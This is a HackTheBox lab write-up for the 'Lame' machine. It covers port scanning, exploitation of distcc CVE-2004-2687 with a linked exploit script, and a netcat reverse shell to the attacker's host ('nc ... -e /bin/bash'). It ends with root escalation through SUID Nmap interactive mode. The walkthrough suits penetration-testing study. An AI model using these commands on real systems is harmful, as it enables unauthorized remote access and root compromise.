---
title: "Lame HackTheBox Writeup: distcc Exploitation and SUID Nmap"
description: >-
  Lame HackTheBox Easy Linux machine writeup covering Exploitation Port 3632 -
  distcc (CVE-2004-2687), Abusing SUID Nmap (Privilege Escalation), with
  practical enumeration, exploitation, foothold, and p
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - lame
  - exploitation-port-3632-distcc-cve-2004-2687
  - abusing-suid-nmap-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Lame

{% embed url="https://app.hackthebox.com/machines/Lame" %}

{% hint style="warning" %}
**Skills:**

* Exploitation Port 3632 - distcc (CVE-2004-2687)
* Abusing SUID Nmap (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2648).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2649).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.3 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2650).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (2651).png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p21,22,139,445,3632 10.10.10.3 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2652).png" alt=""><figcaption></figcaption></figure>

### Port 3632 - distccd

> Distcc is a tool for speeding up the compilation process by using unused resources of other computers on the network. When configured on a machine, it can distribute its compilation tasks to other systems running the distccd daemon and having a compatible compiler.

#### Vulnerability identified

Version 4.2.4 of distccd listens on port 3632 and is vulnerable to CVE-2004-2687. This vulnerability allows an attacker to execute arbitrary commands with the privileges of the user the daemon is running under (often an unprivileged user, but this can vary depending on configuration).

#### Vulnerability Check

To confirm the presence of the vulnerability, we use the following Nmap script:

```bash
nmap -p 3632 10.10.10.3 --script distcc-cve2004-2687
```

The result indicates that the server is indeed vulnerable.

<figure><img src="../../../.gitbook/assets/image (2654).png" alt=""><figcaption></figcaption></figure>

### Exploitation

#### Running a Python script

To exploit the vulnerability, we use the following Python script:

{% embed url="https://github.com/angelpimentell/distcc_cve_2004-2687_exploit" %}

```bash
python3 main.py -i 10.10.10.3 -p 3632
```

This allows us to execute arbitrary commands on the target machine.

<figure><img src="../../../.gitbook/assets/image (2655).png" alt=""><figcaption></figcaption></figure>

#### Running a reverse shell

We listen on port 443:

```bash
nc -nlvp 443
```

We run the following command from the target machine to establish the connection:

```bash
nc 10.10.14.26 443 -e /bin/bash
```

<figure><img src="../../../.gitbook/assets/image (2656).png" alt=""><figcaption></figcaption></figure>

#### Terminal Handling

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2657).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### SUID - Nmap

#### Finding SUID files

We search for files with the SUID bit enabled using the following command:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (886).png" alt=""><figcaption></figcaption></figure>

#### Nmap identification

Among the files listed we find **Nmap**.

#### Exploitation

Nmap can be used interactively to run commands as root. Here are the steps:

Launch Nmap in interactive mode:

```bash
nmap --interactive
```

Run commands as root, for example:

```bash
!whoami
```

This prints "root".

<figure><img src="../../../.gitbook/assets/image (887).png" alt="" width="563"><figcaption></figcaption></figure>

Get a root shell:

```bash
!sh
```

Once in the root shell, access the **root.txt** file to retrieve the flag.

<figure><img src="../../../.gitbook/assets/image (888).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (889).png" alt="" width="488"><figcaption></figcaption></figure>
